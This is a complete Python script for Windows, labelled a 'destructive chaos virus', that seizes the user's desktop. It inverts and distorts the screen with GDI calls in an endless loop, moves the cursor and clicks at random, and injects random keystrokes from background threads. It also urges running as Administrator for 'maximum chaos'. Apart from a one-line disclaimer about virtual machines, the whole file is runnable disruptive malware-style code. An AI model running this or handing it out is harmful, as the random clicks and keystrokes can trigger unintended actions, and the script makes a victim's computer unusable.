import ctypes
import time
import random
import threading
import sys

import win32gui
import win32con
import win32api
import win32com.client
from ctypes import wintypes

# ================== DESTRUCTIVE CHAOS VIRUS ==================
# WARNING: For educational/testing purposes ONLY in a Virtual Machine!
# =================================================================

user32 = ctypes.windll.user32
gdi32 = ctypes.windll.gdi32

def get_screen_size():
    return win32api.GetSystemMetrics(0), win32api.GetSystemMetrics(1)

def invert_screen():
    hdc = user32.GetDC(0)
    w, h = get_screen_size()
    gdi32.PatBlt(hdc, 0, 0, w, h, win32con.DSTINVERT)
    user32.ReleaseDC(0, hdc)

def shake_screen(intensity=20, duration=3):
    hwnd = win32gui.GetDesktopWindow()
    original_pos = win32gui.GetWindowRect(hwnd)
    for _ in range(int(duration * 30)):
        x = random.randint(-intensity, intensity)
        y = random.randint(-intensity, intensity)
        win32gui.SetWindowPos(hwnd, 0, x, y, 0, 0, win32con.SWP_NOSIZE | win32con.SWP_NOZORDER)
        time.sleep(0.015)
    # Reset position
    win32gui.SetWindowPos(hwnd, 0, 0, 0, 0, 0, win32con.SWP_NOSIZE | win32con.SWP_NOZORDER)

def draw_random_lines():
    hdc = user32.GetDC(0)
    w, h = get_screen_size()
    for _ in range(400):
        x1 = random.randint(0, w)
        y1 = random.randint(0, h)
        x2 = random.randint(0, w)
        y2 = random.randint(0, h)
        color = win32api.RGB(random.randint(0,255), random.randint(0,255), random.randint(0,255))
        gdi32.SetPixel(hdc, x1, y1, color)
        gdi32.MoveToEx(hdc, x1, y1, None)
        gdi32.LineTo(hdc, x2, y2)
    user32.ReleaseDC(0, hdc)

def tunnel_effect(steps=200):
    hdc = user32.GetDC(0)
    w, h = get_screen_size()
    for i in range(steps):
        offset = i % 30
        gdi32.StretchBlt(hdc, offset, offset, w - offset*2, h - offset*2,
                         hdc, 0, 0, w, h, win32con.SRCCOPY)
        time.sleep(0.025)
    user32.ReleaseDC(0, hdc)

def mouse_chaos():
    while True:
        try:
            w, h = get_screen_size()
            x = random.randint(0, w)
            y = random.randint(0, h)
            win32api.SetCursorPos((x, y))
            
            if random.random() < 0.25:
                win32api.mouse_event(win32con.MOUSEEVENTF_LEFTDOWN, 0, 0, 0, 0)
                time.sleep(0.05)
                win32api.mouse_event(win32con.MOUSEEVENTF_LEFTUP, 0, 0, 0, 0)
            time.sleep(0.08)
        except:
            break

def keyboard_spam():
    keys = "abcdefghijklmnopqrstuvwxyz ABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890!@#$%^&*()_+-="
    while True:
        try:
            if random.random() < 0.35:
                key = random.choice(keys)
                if key.isalpha() or key.isdigit():
                    win32api.keybd_event(ord(key.upper()), 0, 0, 0)
                    win32api.keybd_event(ord(key.upper()), 0, win32con.KEYEVENTF_KEYUP, 0)
            time.sleep(0.12)
        except:
            break

def main():
    print("🚨 CHAOS VIRUS STARTING IN 3 SECONDS...")
    print("   Press CTRL+C in this window or use Task Manager to stop it.")
    time.sleep(3)

    # Start background chaos threads
    threading.Thread(target=mouse_chaos, daemon=True).start()
    threading.Thread(target=keyboard_spam, daemon=True).start()

    print("💥 Chaos engaged! Good luck recovering your desktop...")

    # Main visual destruction loop
    effects = [invert_screen, shake_screen, draw_random_lines, tunnel_effect]

    try:
        while True:
            # Randomly pick and run effects
            effect = random.choice(effects)
            effect()

            # Occasionally do multiple effects at once
            if random.random() < 0.4:
                invert_screen()
                draw_random_lines()

            if random.random() < 0.25:
                shake_screen(intensity=30, duration=2)

            # Increase intensity over time
            time.sleep(random.uniform(0.3, 1.2))

    except KeyboardInterrupt:
        print("\n\nChaos stopped by user.")
    except Exception as e:
        print(f"Error: {e}")
    finally:
        print("Script terminated.")

if __name__ == "__main__":
    if not ctypes.windll.shell32.IsUserAnAdmin():
        print("⚠️  It's recommended to run this as Administrator for maximum chaos.")
    
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(0)